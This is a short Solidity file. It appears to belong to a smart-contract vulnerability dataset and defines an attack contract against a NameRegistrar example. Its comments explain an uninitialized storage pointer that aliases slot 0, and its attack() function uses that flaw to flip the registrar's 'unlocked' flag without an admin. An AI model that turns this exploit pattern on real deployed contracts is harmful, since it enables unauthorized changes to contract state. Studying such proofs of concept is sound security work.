pragma solidity ^0.4.24;
import "../dataset/other/name_registrar.sol";

// Exploits the uninitialized storage pointer in NameRegistrar.register:
// `NameRecord newRecord;` aliases storage slot 0, which also holds `unlocked`.
// Writing a non-zero `name` therefore flips `unlocked` to true, so the
// `require(unlocked)` at the end of register passes even though no admin ever
// unlocked the registrar.
contract NameRegistrarAttack {
    NameRegistrar public target;

    constructor(address _target) public {
        target = NameRegistrar(_target);
    }

    function attack() public {
        // A non-zero name overwrites slot 0, turning `unlocked` on.
        target.register(bytes32(uint256(1)), address(this));
    }
}
